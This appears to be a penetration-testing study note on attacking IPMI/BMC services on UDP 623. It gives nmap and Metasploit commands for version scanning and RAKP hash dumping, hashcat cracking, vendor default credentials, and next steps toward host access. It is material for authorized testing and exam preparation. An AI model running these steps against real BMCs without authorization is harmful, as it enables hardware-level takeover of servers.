# IPMI — 623 UDP

## Goal

BMC version, default credentials, password hashes. A BMC is often the way to hardware-level access.

## Enumeration

### Footprinting

```shell
nmap <ip> -p 623 -sU -sV -sC              # IPMI version, BMC info
nmap <ip> -p 623 -sU --script ipmi*       # all ipmi scripts
nmap <ip> -p 623 -sU --script ipmi-version
msfconsole -q -x "use auxiliary/scanner/ipmi/ipmi_version; set RHOSTS <ip>; run"
```

### Dumping hashes

```shell
msfconsole -q -x "use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS <ip>; run"
```

> IPMI 2.0 RAKP sends the password hash **before** authentication (CVE-2013-4786).

## Attacks

Full list with commands: [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/623-UDP IPMI/IPMI Attacks|IPMI Attacks]].

| # | Attack | Dedicated note |
|---|--------|----------------|
| 1 | Default credentials | — |
| 2 | RAKP hash dump → crack | [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/623-UDP IPMI/rak-the-ripper.pl\|rak-the-ripper.pl]] |
| 3 | BMC access → host access | — |

## Dangerous Settings

```shell
# Default credentials
# RAKP flaw in IPMI 2.0: the server sends the hash before authentication
# Crack with rak-the-ripper.pl, then hashcat -m 7300
```

### Default credentials

| Product | Credentials |
| --- | --- |
| Dell iDRAC | `root:calvin` |
| HP iLO | `Administrator:<8 random chars with numbers and uppercase>` |
| Supermicro IPMI | `ADMIN:ADMIN` |

> Try the same credentials over SSH or Telnet: many BMCs expose them there too.

## Next

| Finding | Go to |
| --- | --- |
| Cracked BMC password | log in to the web UI, then SSH/Telnet |
| BMC admin | console access, virtual media, reboot |
| Hash | `hashcat -m 7300` |

## Seen in

- No machine in the vault uses IPMI yet. The only matches are an nmap OS guess mentioning iDRAC in [[OSCP/Proving Grounds/Linux/ClamAV/Port Scan|ClamAV Port Scan]], which is not a real IPMI service.
